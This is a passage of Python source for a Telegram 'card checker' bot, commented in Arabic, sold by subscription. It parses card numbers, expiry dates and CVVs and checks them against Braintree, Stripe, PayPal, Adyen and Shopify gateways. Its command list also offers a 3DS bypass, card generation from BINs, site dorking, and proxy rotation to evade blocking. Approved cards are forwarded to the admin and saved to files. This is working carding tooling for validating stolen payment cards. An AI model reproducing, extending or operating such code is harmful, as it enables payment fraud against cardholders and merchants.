        created_at = datetime.now().strftime('%Y-%m-%d %H:%M:%S.%f')
        cursor.execute('''
        INSERT INTO subscription_codes (code, duration_days, duration_hours, duration_minutes, created_at, is_redeemed, redeemed_by_user_id)
        VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (code, duration_days, duration_hours, duration_minutes, created_at, 0, None))
        conn.commit()
        return True
    except sqlite3.IntegrityError as e:
        logging.error(f"Duplicate code error: {e}. Code: {code}")
        return False
    except Exception as e:
        logging.error(f"Error storing subscription code {code}: {e}")
        return False
    finally:
        if conn:
            conn.close()

def luhn_check(card_number):
    def digits_of(n):
        return [int(d) for d in str(n)]
    digits = digits_of(card_number)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    for d in even_digits:
        checksum += sum(digits_of(d * 2))
    return checksum % 10 == 0

def parse_card_formats(input_string, apply_luhn=True):
    valid_cards = []
    card_pattern = re.compile(
        r'(\d{13,19})'
        r'\s*[' + re.escape(r'|/:,\s') + r']+\s*'
        r'(\d{1,2})'
        r'\s*[' + re.escape(r'|/:,\s') + r']+\s*'
        r'(\d{2}|\d{4})'
        r'\s*[' + re.escape(r'|/:,\s') + r']+\s*'
        r'(\d{3,4})'
    )
    matches = card_pattern.findall(input_string)
    for match in matches:
        cc, month, year, cvv = match
        if len(year) == 2 and year.isdigit():
            year = f"20{year}"
        if len(month) == 1 and month.isdigit():
            month = '0' + month
        if cc.isdigit() and month.isdigit() and year.isdigit() and cvv.isdigit():
            try:
                month_int = int(month)
                year_int = int(year)
                current_year = datetime.now().year
                if not (1 <= month_int <= 12):
                    continue
                formatted_card = f"{cc}|{month}|{year}|{cvv}"
                if apply_luhn and not luhn_check(cc):
                    continue
                valid_cards.append(formatted_card)
            except ValueError:
                 continue
            except Exception as e:
                 logging.error(f"Unexpected error during card validation for match {match}. Original: {input_string}. Error: {e}")
                 continue
    return list(dict.fromkeys(valid_cards))

def check_subscription_and_stop(user_id):
    while True:
        try:
            expiry_time = get_subscription(user_id)
            if not expiry_time:
                remove_subscription(user_id)
                if is_user_busy(user_id):
                    active_checkers[user_id].stop()
                break
            current_time = datetime.now()
            try:
                expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
                if current_time < expiry_dt:
                    active = True
                else:
                    active = False
            except ValueError:
                active = False
            if not active:
                try:
                    bot.send_message(user_id, "Your subscription has expired. Please renew your subscription.")
                except Exception as e:
                    logging.warning(f"Failed to send expiry message to user {user_id}: {e}")
                remove_subscription(user_id)
                if is_user_busy(user_id):
                    active_checkers[user_id].stop()
                break
        except Exception as e:
            logging.error(f"Error in subscription check for user {user_id}: {e}")
            break
        time.sleep(60)

def is_channel_member(user_id):
    if user_id == admin_id: return True
    try:
        chat_member = bot.get_chat_member(CHANNEL_ID if CHANNEL_ID else CHANNEL_USERNAME, user_id)
        return chat_member.status in ['member', 'administrator', 'creator']
    except Exception as e:
        if "chat not found" not in str(e).lower() and "bad request" not in str(e).lower():
            logging.error(f"Error checking channel membership for {user_id}: {e}")
        return True

def is_group_member(user_id):
    if user_id == admin_id: return True
    try:
        chat_member = bot.get_chat_member(GROUP_ID if GROUP_ID else GROUP_USERNAME, user_id)
        return chat_member.status in ['member', 'administrator', 'creator']
    except Exception as e:
        logging.error(f"Error checking group membership for {user_id}: {e}")
        return True

def check_membership(user_id, chat_id):
    if not is_channel_member(user_id) or not is_group_member(user_id):
        markup = types.InlineKeyboardMarkup(row_width=1)
        if not is_channel_member(user_id):
            markup.add(types.InlineKeyboardButton("انضم للقناة أولاً", url=CHANNEL_LINK))
        if not is_group_member(user_id):
            markup.add(types.InlineKeyboardButton("انضم للمجموعة أولاً", url=GROUP_LINK))
        markup.add(types.InlineKeyboardButton("✅ تحقق من الانضمام", callback_data="check_membership"))
        msg = f"⚠️ <b>يجب الانضمام إلى قناتنا ومجموعتنا أولاً لاستخدام البوت:</b>\n\n📢 القناة: {CHANNEL_LINK}\n👥 المجموعة: {GROUP_LINK}"
        try:
            bot.send_message(chat_id, premium_emoji(msg), reply_markup=markup, parse_mode='HTML')
        except:
            try: bot.send_message(chat_id, msg, reply_markup=markup, parse_mode='HTML')
            except: pass
        return False
    return True
# ==================== Per-User Proxies (file-based) ====================
def _ensure_user_proxies_dir():
    if not os.path.exists(USER_PROXIES_DIR):
        os.makedirs(USER_PROXIES_DIR)

def _user_proxy_file(user_id):
    return os.path.join(USER_PROXIES_DIR, f"{user_id}.txt")

def _read_proxy_file(path):
    if not os.path.exists(path):
        return []
    try:
        with open(path, 'r', encoding='utf-8', errors='ignore') as f:
            return [l.strip() for l in f if l.strip()]
    except Exception:
        return []

def get_user_proxies(user_id):
    """قائمة بروكسيات المستخدم العادي"""
    return _read_proxy_file(_user_proxy_file(user_id))

def save_user_proxies(user_id, proxies_text):
    _ensure_user_proxies_dir()
    lines = [l.strip() for l in proxies_text.splitlines() if l.strip()]
    # شيل المكرر مع الحفاظ على الترتيب
    lines = list(dict.fromkeys(lines))
    with open(_user_proxy_file(user_id), 'w', encoding='utf-8') as f:
        f.write("\n".join(lines))
    return len(lines)

def clear_user_proxies(user_id):
    path = _user_proxy_file(user_id)
    if os.path.exists(path):
        try:
            os.remove(path)
        except Exception:
            pass

def get_admin_combined_proxies():
    """كل البروكسيات: proxy.txt + كل ملفات المستخدمين"""
    all_proxies = []
    # proxy.txt للأدمن
    if os.path.exists('proxy.txt'):
        all_proxies.extend(_read_proxy_file('proxy.txt'))
    # ملفات كل المستخدمين
    if os.path.exists(USER_PROXIES_DIR):
        for fname in os.listdir(USER_PROXIES_DIR):
            if fname.endswith('.txt'):
                all_proxies.extend(_read_proxy_file(os.path.join(USER_PROXIES_DIR, fname)))
    return list(dict.fromkeys(all_proxies))

def get_effective_proxies(user_id):
    """القائمة الفعّالة للفحص حسب هوية المستخدم"""
    if user_id == admin_id:
        return get_admin_combined_proxies()
    return get_user_proxies(user_id)


def get_gateway_proxies(user_id, gateway):
    """
    Return proxies for a specific gateway for a user.
    - Admin: per-gateway toggle in (admin_id, gateway)
             False → Direct
             True → force proxy
             None → default per gateway
    - Regular user: same logic with their own file.
    
    Defaults:
        - stripe_magazine → Direct (زي ZERO)
        - باقي البوابات   → Proxy
    """
    use_proxy, _ = get_user_proxy_setting(user_id, gateway)

    # True = force proxy → ارجع قائمة المستخدم/الأدمن
    if use_proxy is True:
        if user_id == admin_id:
            return get_admin_combined_proxies()
        return get_user_proxies(user_id)

    # False = force Direct
    if use_proxy is False:
        return []

    # None = الافتراضي حسب البوابة
    if gateway == 'stripe_3ds':
        # 3DS محتاج IP نضيف — Direct افتراضياً
        return []

    if gateway == 'bt_612':
        # cookie-based BigCommerce flow — Direct افتراضياً
        return []

    if gateway == 'stripe_magazine':
        # لو عند المستخدم بروكسيات، استخدمها للمجاز بدل Direct (الموقع بيحجب Direct بـ403)
        if user_id == admin_id:
            return get_admin_combined_proxies()
        return get_user_proxies(user_id)
        # داخل الدالة get_gateway_proxies
    if gateway == 'stripe_2usd':
        if user_id == admin_id:
            return get_admin_combined_proxies()
        return get_user_proxies(user_id)
    # braintree_1usd — نفس السلوك الافتراضي، مش محتاج تعديل
    # باقي البوابات: Proxy افتراضيًا
    if user_id == admin_id:
        return get_admin_combined_proxies()
    return get_user_proxies(user_id)

def user_can_check(user_id):
    """هل المستخدم عنده بروكسيات كافية للفحص؟"""
    return len(get_effective_proxies(user_id)) > 0

def require_proxies_or_warn(chat_id, user_id):
    """
    يتحقق من وجود بروكسيات. لو مفيش، يبعت رسالة فيها الأوامر ويرجع False.
    """
    if user_can_check(user_id):
        return True

    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(types.InlineKeyboardButton(
        "⚙️ فتح الإعدادات",
        callback_data=f"settings_{chat_id}_{user_id}",
        style="success",
        icon_custom_emoji_id="5226702984204797593"
    ))

    text = premium_emoji(
        "❌ <b>ما عندكش بروكسيات محفوظة</b>\n\n"
        "من غير بروكسيات، البوت مش هيقدر يفحص صح.\n"
        "لازم تضيف قائمتك الأول.\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "📋 <b>الأوامر اللي تحتاجها</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"

        "➕ <b>إضافة قائمة بروكسيات</b>\n"
        "<i>تضيف قائمة بروكسياتك مرة واحدة وتستخدم في كل البوابات.</i>\n"
        "📁 Settings → 🌐 إعدادات البروكسي → ➕ إضافة / استبدال القائمة\n\n"

        "📋 <b>عرض قائمتك</b>\n"
        "<i>تشوف كل البروكسيات اللي أضفتها.</i>\n"
        "📁 Settings → 🌐 إعدادات البروكسي → 📋 عرض قائمتي\n\n"

        "🗑️ <b>حذف قائمتك</b>\n"
        "<i>تحذف كل البروكسيات المسجّلة عندك.</i>\n"
        "📁 Settings → 🌐 إعدادات البروكسي → 🗑️ حذف القائمة\n\n"

        "━━━━━━━━━━━━━━━━━━━━\n"
        "💡 <b>الصيغ المدعومة للبروكسي</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "<code>ip:port:user:pass</code>\n"
        "<code>user:pass@ip:port</code>\n"
        "<code>ip:port</code>\n\n"

        "⚡ <b>ليه البروكسيات مهمة؟</b>\n"
        "البروكسيات بتخلي الفحص أسرع وأكتر دقة،\n"
        "وبتمنع الحظر من المواقع."
    )

    bot.send_message(chat_id, text, reply_markup=markup, parse_mode='HTML')
    return False
def send_to_admin(card, result_type, bank, scheme, card_type, country, emoji, gateway_name, user_id, username, level=""):
    if user_id == admin_id:
        return
    try:
        if level and level != "Unknown":
            bin_display = f"{card[:6]} - {scheme} - {level} - {card_type}"
        else:
            bin_display = f"{card[:6]} - {scheme} - {card_type}"
        if username and username != 'N/A':
            user_display = f"@{username} (User ID: {user_id})"
        else:
            user_display = f"User ID: {user_id}"
        sections = [
            ("💳 CARD", card),
            ("✨ STATUS", "APPROVED ✅"),
            ("📝 RESULT", f"#𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃 ✅ - {result_type}"),
            ("⚙️ GATEWAY", "Mejor Braintree 1$ 🔥" if "Braintree" in gateway_name else gateway_name),
            ("SEPARATOR", ""),
            ("📊 BIN", bin_display),
            ("🌍 COUNTRY", f"{country} - {emoji}"),
            ("🏦 BANK", bank),
            ("SEPARATOR", ""),
            ("🤵 BY", user_display),
            ("SEPARATOR", ""),
            ("👨‍💻 DEV", "@WTF_Ughh")
        ]
        msg = format_bot_message("👑 ADMIN ALERT: HIT", sections)
        admin_bot.send_message(admin_id, msg, parse_mode='HTML')
    except Exception as e:
        logging.error(f"Error sending card to admin: {e}")
def send_to_admin_charge(card, result_type, bank, scheme, card_type, country, emoji, gateway_name, user_id, username, level=""):
    if user_id == admin_id:
        return
    try:
        if level and level != "Unknown":
            bin_display = f"{card[:6]} - {scheme} - {level} - {card_type}"
        else:
            bin_display = f"{card[:6]} - {scheme} - {card_type}"
        if username and username != 'N/A':
            user_display = f"@{username} (User ID: {user_id})"
        else:
            user_display = f"User ID: {user_id}"
        sections = [
            ("💳 CARD", card),
            ("✨ STATUS", "APPROVED ✅"),
            ("📝 RESULT", f"#{result_type}"),
            ("⚙️ GATEWAY", gateway_name),
            ("SEPARATOR", ""),
            ("📊 BIN", bin_display),
            ("🌍 COUNTRY", f"{country} - {emoji}"),
            ("🏦 BANK", bank),
            ("SEPARATOR", ""),
            ("🤵 BY", user_display),
            ("SEPARATOR", ""),
            ("👨‍💻 DEV", "@WTF_Ughh")
        ]
        msg = format_bot_message("👑 ADMIN ALERT: CHARGE", sections)
        admin_bot.send_message(admin_id, msg, parse_mode='HTML')
    except Exception as e:
        logging.error(f"Error sending card to admin: {e}")

def send_approved_summary_file(bot_instance, user_id, gateway_name, approved_cards, force=False):
    """
    يبعت ملف TXT فيه البطاقات الـ APPROVED في نهاية الفحص.
    force=True  → يبعت الملف حتى لو كانت بطاقة واحدة (للأدمن).
    force=False → يبعته بس لو الفحص جماعي (أكتر من بطاقة).
    """
    if not approved_cards:
        return
    if not force and len(approved_cards) < 2:
        return
    ts = int(time.time())
    gw_slug = re.sub(r'[^a-z0-9]+', '_', gateway_name.lower()).strip('_') or 'gateway'
    fname = f"approved_{gw_slug}_{user_id}_{ts}.txt"
    try:
        with open(fname, 'w', encoding='utf-8') as f:
            f.write("━" * 40 + "\n")
            f.write("        ✅  APPROVED CARDS\n")
            f.write("━" * 40 + "\n\n")
            for i, c in enumerate(approved_cards, 1):
                f.write(f"  {i:>3}. {c}\n")
            f.write("\n" + "━" * 40 + "\n")
            f.write(f"  ⚙️  Gateway : {gateway_name}\n")
            f.write(f"  📊  Total   : {len(approved_cards)}\n")
            f.write(f"  ⏱️  Time    : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("━" * 40 + "\n")
        with open(fname, 'rb') as f:
            bot_instance.send_document(
                user_id, f,
                caption=premium_emoji(
                    f"✅ <b>Approved Cards — {gateway_name}</b>\n\n"
                    f"📊 <b>{len(approved_cards)}</b> card(s) saved"
                ),
                parse_mode='HTML'
            )
        try:
            os.remove(fname)
        except Exception:
            pass
    except Exception as e:
        logging.error(f"[summary] approved file send failed: {e}")

@bot.message_handler(commands=["admin", ".admin"])
def admin_panel(message):
    if message.from_user.id == admin_id:
        try:
            admin_panel_state[admin_id] = {
                "page": 1,
                "message_id": None,
                "chat_id": None,
                "subscribers": []
            }
            markup = types.InlineKeyboardMarkup(row_width=2)
            btn1 = types.InlineKeyboardButton("قائمة المشتركين", callback_data="list_subscribers", style="primary", icon_custom_emoji_id="5373012449597335010")
            btn2 = types.InlineKeyboardButton("إحصائيات", callback_data="show_statistics", style="primary", icon_custom_emoji_id="5231200819986047254")
            btn3 = types.InlineKeyboardButton("إنشاء أكواد اشتراك", callback_data="generate_subscription_codes", style="success", icon_custom_emoji_id="6267039884016358504")
            btn4 = types.InlineKeyboardButton("رسالة جماعية", callback_data="broadcast_message", style="primary", icon_custom_emoji_id="5409048419211682843")
            btn5 = types.InlineKeyboardButton("Add Gateway", callback_data="add_gateway", style="success", icon_custom_emoji_id="6066395745139824604")
            btn6 = types.InlineKeyboardButton("تحديث اللوحة", callback_data="refresh_admin", style="danger", icon_custom_emoji_id="5226702984204797593")
            markup.add(btn1, btn2, btn3, btn4, btn5, btn6)
            bot.send_message(
                message.chat.id,
                "🛠️ <b>لوحة تحكم الأدمن</b> 🛠️\n\nاختر أحد الخيارات:",
                reply_markup=markup,
                parse_mode="HTML"
            )
        except Exception as e:
            logging.error(f"Error in admin_panel: {str(e)}")
            bot.reply_to(message, ("⚠️ حدث خطأ في تحميل لوحة التحكم"))
    else:
        bot.reply_to(message, "⛔ ليس لديك صلاحية الوصول!")

@bot.callback_query_handler(func=lambda call: call.data == "refresh_admin")
def refresh_admin_panel(call):
    if call.from_user.id == admin_id:
        try:
            markup = types.InlineKeyboardMarkup(row_width=2)
            btn1 = types.InlineKeyboardButton("قائمة المشتركين", callback_data="list_subscribers", style="primary", icon_custom_emoji_id="5373012449597335010")
            btn2 = types.InlineKeyboardButton("إحصائيات", callback_data="show_statistics", style="primary", icon_custom_emoji_id="5231200819986047254")
            btn3 = types.InlineKeyboardButton("إنشاء أكواد اشتراك", callback_data="generate_subscription_codes", style="success", icon_custom_emoji_id="6267039884016358504")
            btn4 = types.InlineKeyboardButton("رسالة جماعية", callback_data="broadcast_message", style="primary", icon_custom_emoji_id="5409048419211682843")
            btn5 = types.InlineKeyboardButton("Add Gateway", callback_data="add_gateway", style="success", icon_custom_emoji_id="6066395745139824604")
            btn6 = types.InlineKeyboardButton("تحديث اللوحة", callback_data="refresh_admin", style="danger", icon_custom_emoji_id="5226702984204797593")
            markup.add(btn1, btn2, btn3, btn4, btn5, btn6)
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text="🛠️ تم تحديث لوحة التحكم 🛠️",
                reply_markup=markup,
                parse_mode="HTML"
            )
            bot.answer_callback_query(call.id, "تم التحديث")
        except Exception as e:
            logging.error(f"Error refreshing admin panel: {str(e)}")
            bot.answer_callback_query(call.id, "⚠️ فشل التحديث")

def verify_db_structure():
    conn = sqlite3.connect('subscriptions.db')
    cursor = conn.cursor()
    cursor.execute("PRAGMA table_info(subscriptions)")
    columns = [column[1] for column in cursor.fetchall()]
    if 'expiry_time_mejor' not in columns:
        try:
            cursor.execute("ALTER TABLE subscriptions ADD COLUMN expiry_time_mejor DATETIME")
            logging.info("Added expiry_time_mejor column to subscriptions table")
        except Exception as e:
            logging.error(f"Failed to add expiry_time_mejor column: {e}")
    conn.commit()
    conn.close()

@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def verify_membership(call):
    user_id = call.from_user.id
    if is_channel_member(user_id) and is_group_member(user_id):
        try:
            bot.delete_message(call.message.chat.id, call.message.message_id)
            bot.send_message(call.message.chat.id, "✅ تم التحقق من عضويتك بنجاح! يمكنك الآن استخدام البوت.")
        except Exception as e:
            logging.error(f"Error during verify_membership: {e}")
    else:
        bot.answer_callback_query(call.id, "⚠️ لم تنضم بعد! الرجاء الانضمام ثم الضغط على التحقق", show_alert=True)

@bot.message_handler(commands=["start", ".start"])
def start(message):
    user_id = message.from_user.id
    username = message.from_user.username if message.from_user.username else "N/A"
    add_start_user(user_id, username)

    # ── امسح أي حالة معلقة عشان ForceReply القديم ما يأثرش ──
    settings_state.pop(user_id, None)
    globalyo_pending.pop(user_id, None)
    stripe3ds_pending.pop(user_id, None)
    admin_panel_state.pop(user_id, None)

    if not check_membership(user_id, message.chat.id):
        return
    animation_url ="https://t.me/wtf_ugh/7"
    markup = types.InlineKeyboardMarkup(row_width=1)
    commands_button = types.InlineKeyboardButton("Commands List", callback_data=f'commands_{message.chat.id}_{user_id}', style="primary", icon_custom_emoji_id="5409048419211682843")
    settings_button = types.InlineKeyboardButton("⚙️ Settings", callback_data=f'settings_{message.chat.id}_{user_id}', style="primary", icon_custom_emoji_id="5226702984204797593")
    markup.add(commands_button)
    markup.add(settings_button)
    try:
        bot.send_animation(
            message.chat.id,
            animation_url,
            caption=premium_emoji("<b>👋 Welcome to mejor Checker Bot!</b>\n\n<b>🚀 Your ultimate tool for fast and reliable card checking.</b>\n\n<b>💎 If you have not subscribed, contact the developer @WTF_Ughh to activate your subscription.</b>"),
            reply_markup=markup
        )
    except Exception as e:
        logging.error(f"Error sending start animation to {user_id}: {e}")
        bot.send_message(
            message.chat.id,
            premium_emoji("<b>👋 Welcome to mejor Checker Bot!</b>\n\n<b>🚀 Your ultimate tool for fast and reliable card checking.</b>\n\n<b>💎 If you have not subscribed, contact the developer @WTF_Ughh to activate your subscription.</b>"),
            reply_markup=markup
        )

@bot.callback_query_handler(func=lambda call: call.data.startswith("commands_"))
def handle_commands_callback(call):
    try:
        parts = call.data.split("_")
        if len(parts) >= 3:
            chat_id_from_callback = int(parts[1])
            user_id_from_callback = int(parts[2])
            if call.from_user.id != user_id_from_callback:
                 bot.answer_callback_query(call.id, "هذا الزر ليس لك!")
                 return
        else:
             logging.warning(f"Unexpected commands callback data format: {call.data}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
             return
    except (ValueError, IndexError):
         logging.error(f"Failed to parse commands callback data: {call.data}")
         bot.answer_callback_query(call.id, "خطأ في معالجة البيانات.")
         return
    except Exception as e:
         logging.error(f"An error occurred in handle_commands_callback: {e}")
         bot.answer_callback_query(call.id, "حدث خطأ غير متوقع.")
         return

    commands_list = premium_emoji(
        "📜 <b>Available Commands</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"

        "👑 <b>Subscribers</b>\n"
        "💳 <code>/chk [cards]</code> — Braintree Auth\n"
        "🔐 <code>/vbv [cards]</code> — Braintree VBV 3DS2\n"
        "💸 <code>/bt [cards]</code> — Braintree $1 Charge\n"
        "🅿️ <code>/bp [cards]</code> — Braintree PayPal\n"
        "💸 <code>/pp [cards]</code> — PayPal Charge $7\n"
        "💳 <code>/st [cards]</code> — Stripe Auth (4 gateways)\n"
        "💳 <code>/stt [cards]</code> — Stripe Magazine\n"
        "🔥 <code>/sd [cards]</code> — Stripe Charge $1\n"
        "💸 <code>/sc [cards]</code> — Stripe Charge $2\n"
        "🔐 <code>/ss URL cards</code> — Stripe 3DS Bypass\n"
        "💰 <code>/me [cards]</code> — Montana PayPal $1\n"
        "💳 <code>/ch [cards]</code> — Mejor Charge $5\n"
        "🎲 <code>/rr [cards]</code> — Random Charge\n"
        "🏧 <code>/ad [cards]</code> — Adyen $13\n"
        "💸 <code>/nmi [cards]</code> — NMI $10 Charge\n"
        "🛍️ <code>/sh [cards]</code> — Shopify\n"
        "🛍️ <code>/cc [card]</code> — Shopify (single)\n\n"

        "🆓 <b>Free Mode (1 card)</b>\n"
        "🆓 <code>/free [card]</code> — Mejor Auth\n"
        "🆓 <code>/fp [card]</code> — Stripe Donate $1 🔥\n"
        "🆓 <code>/fch [card]</code> — Mejor Charge $5\n\n"

        "🛠️ <b>General</b>\n"
        "👤 <code>/start</code> — Restart bot\n"
        "🚫 <code>/stop</code> — Stop scan(s)\n"
        "🔑 <code>/redeem [code]</code> — Redeem subscription\n"
        "🎲 <code>/gen BIN count</code> — Generate cards\n"
        "🎮 <code>/mdacc</code> — Midasbuy account (pin/claim)\n"
        "🎯 <code>/mdset</code> — Midasbuy player + country\n\n"

        "👑 <b>Admin Only</b>\n"
        "🛠️ <code>/admin</code> — Admin panel\n"
        "🌐 <code>/proxy</code> — Turbo proxy check\n"
        "➕ <code>/addproxy</code> — Add proxies\n"
        "📥 <code>/getproxy</code> — Download proxy.txt\n"
        "🧹 <code>/clearproxy</code> — Clear proxies\n"
        "🗑️ <code>/rmproxy [kw]</code> — Remove proxy by keyword\n"
        "🛍️ <code>/site</code> — Turbo site check\n"
        "🗑️ <code>/rm [url]</code> — Remove site\n"
        "📥 <code>/sites</code> — Download sites.txt\n"
        "🔍 <code>/dork [query]</code> — Search new sites\n"
        "🔄 <code>/refreshsites [query]</code> — Refresh sites.txt\n"
        "🧪 <code>/gate [url]</code> — Check payment gateway\n\n"

        "━━━━━━━━━━━━━━━━━━━━\n"
        "💎 <b>Contact:</b> @WTF_Ughh"
    )

    try:
        bot.edit_message_caption(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            caption=commands_list,
            reply_markup=types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("Back to Main Menu", callback_data=f"start_{call.message.chat.id}_{call.from_user.id}", style="danger", icon_custom_emoji_id="6267019543051244106")),
            parse_mode="HTML"
        )
        bot.answer_callback_query(call.id)
    except Exception as e:
        logging.warning(f"Failed to edit message for commands callback: {e}")
        try:
             bot.send_message(call.message.chat.id, commands_list, parse_mode="HTML")
             bot.answer_callback_query(call.id, "Sent commands list as a new message.")
        except Exception as e_send:
             logging.error(f"Failed to send commands list as new message: {e_send}")

@bot.callback_query_handler(func=lambda call: call.data.startswith("start_"))
def handle_back_to_start(call):
    try:
        parts = call.data.split("_")
        if len(parts) >= 3:
            chat_id_from_callback = int(parts[1])
            user_id_from_callback = int(parts[2])
            if call.from_user.id != user_id_from_callback:
                 bot.answer_callback_query(call.id, "هذا الزر ليس لك!")
                 return
        else:
             logging.warning(f"Unexpected start callback data format: {call.data}")
             bot.answer_callback_query(call.id, "خطأ في البيانات.")
             return
        animation_url = "https://t.me/wtf_ugh/7"
        markup = types.InlineKeyboardMarkup(row_width=1)
        commands_button = types.InlineKeyboardButton("Commands List", callback_data=f'commands_{call.message.chat.id}_{call.from_user.id}', style="primary", icon_custom_emoji_id="5409048419211682843")
        settings_button = types.InlineKeyboardButton("⚙️ Settings", callback_data=f'settings_{call.message.chat.id}_{call.from_user.id}', style="primary", icon_custom_emoji_id="5226702984204797593")
        markup.add(commands_button)
        markup.add(settings_button)
        bot.edit_message_media(
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            media=types.InputMediaAnimation(animation_url, caption=premium_emoji("<b>👋 Welcome to mejor Checker Bot!</b>\n\n<b>🚀 Your ultimate tool for fast and reliable card checking.</b>\n\n<b>💎 If you have not subscribed, contact the developer @WTF_Ughh to activate your subscription.</b>"), parse_mode="HTML"),
            reply_markup=markup
        )
        bot.answer_callback_query(call.id)
    except Exception as e:
        logging.warning(f"Failed to edit message back to start animation: {e}")
        try:
            mock_message = call.message
            mock_message.from_user = call.from_user
            start(mock_message)
            bot.answer_callback_query(call.id, "Sent start message as a new message.")
        except Exception as e_send:
             logging.error(f"Failed to send start message as new message: {e_send}")

@bot.message_handler(commands=["redeem", ".redeem"])
def redeem_code(message):
    if not check_membership(message.from_user.id, message.chat.id):
        return
    user_id = message.from_user.id
    try:
        code_input = message.text.split()[1] if len(message.text.split()) > 1 else None
        if not code_input:
            bot.reply_to(message, "Usage: /redeem CODE")
            return
        conn = sqlite3.connect('subscriptions.db')
        cursor = conn.cursor()
        cursor.execute('''
            SELECT duration_days, duration_hours, duration_minutes 
            FROM subscription_codes 
            WHERE code = ? AND is_redeemed = 0
        ''', (code_input,))
        code_data = cursor.fetchone()
        if code_data:
            days, hours, mins = code_data
            time_delta = timedelta(days=days, hours=hours, minutes=mins)
            cursor.execute('''
                UPDATE subscription_codes 
                SET is_redeemed = 1, redeemed_by_user_id = ?
                WHERE code = ?
            ''', (user_id, code_input))
            conn.commit()
            if add_subscription(user_id, time_delta):
                bot.reply_to(message, premium_emoji(f"✅ تم تفعيل الكود بنجاح! اشتراكك مفعل الآن في بوابة mejor."))
            else:
                bot.reply_to(message, premium_emoji("❌ فشل في تفعيل الاشتراك"))
        else:
            bot.reply_to(message, premium_emoji("❌ الكود غير صالح أو مستخدم بالفعل"))
    except Exception as e:
        logging.error(f"Error in redeem_code: {e}")
        bot.reply_to(message, premium_emoji("❌ حدث خطأ أثناء معالجة الكود"))
        
@bot.message_handler(commands=["free", ".free"])
def free_checker(message):
    user_id = message.from_user.id
    if not check_membership(user_id, message.chat.id):
        return
    expiry_time = get_subscription(user_id)
    if expiry_time and user_id != admin_id:   # ← الأدمن بيتخطى الفحص
        try:
            expiry_dt = datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S.%f') if '.' in expiry_time else datetime.strptime(expiry_time, '%Y-%m-%d %H:%M:%S')
            if datetime.now() < expiry_dt:
                bot.reply_to(message, "⚠️ أنت مشترك حاليًا. لا يمكنك استخدام الأمر المجاني. يرجى استخدام الأمر /chk للمشتركين.")
                return
        except:
            pass
    if user_id != admin_id and not free_cooldown.can_proceed(user_id):
        remaining = free_cooldown.get_remaining_time(user_id)
        bot.reply_to(message, f"⏳ يجب عليك الانتظار {remaining} ثانية قبل المحاولة مرة أخرى.")
        return
    input_text = ""
    if message.reply_to_message and message.reply_to_message.text:
        input_text = message.reply_to_message.text
    elif len(message.text.split()) > 1:
        input_text = message.text.split(maxsplit=1)[1].strip()
    else:
        bot.reply_to(message, text=premium_emoji("❌ يرجى إرسال بطاقة واحدة بعد الأمر مباشرة أو الرد على رسالة تحتوي على بطاقة."))
        return
    cards_to_check = parse_card_formats(input_text)
    if not cards_to_check:
        bot.reply_to(message, text=premium_emoji("❌ لم يتم العثور على بطاقة صالحة."))
        return
    if len(cards_to_check) > 1:
        bot.reply_to(message, text=premium_emoji("⚠️ يمكن فحص بطاقة واحدة فقط في الوضع المجاني. سيتم فحص البطاقة الأولى فقط."))
    card_to_check = cards_to_check[0]
    bot.reply_to(message, text=premium_emoji("🔍 يتم فحص بطاقتك الآن عبر بوابة mejor..."))
    checker_thread = threading.Thread(target=process_free_card, args=(message.chat.id, user_id, card_to_check, message.from_user.username))
    checker_thread.start()

def process_free_card(chat_id, user_id, card, username):
    try:
        time.sleep(random.uniform(0, 1))
        max_attempts = 3
        mejor_result_dict = None
        attempt = 0
        while attempt < max_attempts:
            try:
                mejor_result_dict = Tele(card)
                if mejor_result_dict and mejor_result_dict.get('status') != 'error':
                    if mejor_result_dict.get('status') == 'approved':
                        break
                    if mejor_result_dict.get('status') == 'declined' and mejor_result_dict.get('message'):
                        if mejor_result_dict.get('message') != 'Transaction declined':
                            break
            except Exception as e:
                logging.warning(f"Attempt {attempt + 1} failed for free card {card}: {e}")
            attempt += 1
            if attempt < max_attempts:
                time.sleep(random.uniform(0, 1))
        if not mejor_result_dict:
            mejor_result_dict = {
                'status': 'error',
                'message': 'Failed to get response after multiple attempts',
                'card_info': {},
                'proxy_ip': 'Device IP'
            }
        errors_logger.info(f"User {user_id} free check for {card}... Raw mejor result: {json.dumps(mejor_result_dict, ensure_ascii=False)}")
        gateway_card_info = mejor_result_dict.get('card_info', {})
        bank = gateway_card_info.get('bank_name', "N/A")
        scheme = gateway_card_info.get('scheme', "N/A")
        card_type = gateway_card_info.get('type', "N/A")
        country = gateway_card_info.get('country_full_name', "N/A")
        emoji = gateway_card_info.get('country_flag', "🌍")
        level = gateway_card_info.get('level', "N/A")
        bin_format = gateway_card_info.get('bin_format', f"{card[:6]} - {scheme} - {card_type}")
        proxy_ip = mejor_result_dict.get('proxy_ip', 'Device IP')
        formatted_ip = format_ip_display(proxy_ip)
        if bank == "N/A" or scheme == "N/A" or card_type == "N/A" or country == "N/A":
            bin_info = get_bin_info(card[:6])
            bank = bin_info['bank'] if bank == "N/A" else bank
            scheme = bin_info['scheme'] if scheme == "N/A" else scheme
            card_type = bin_info['type'] if card_type == "N/A" else card_type
            country = bin_info['country'] if country == "N/A" else country
            emoji = bin_info['emoji'] if emoji == "🌍" else emoji
            level = "Unknown"
        gateway_status = mejor_result_dict.get('status', 'declined')
        gateway_message = mejor_result_dict.get('message', '')
        if gateway_status == 'approved':
            result_type = "#CVV"
            status_emoji = "𝐀𝐏𝐏𝐑𝐎𝐕𝐄𝐃  ✅"
        else:
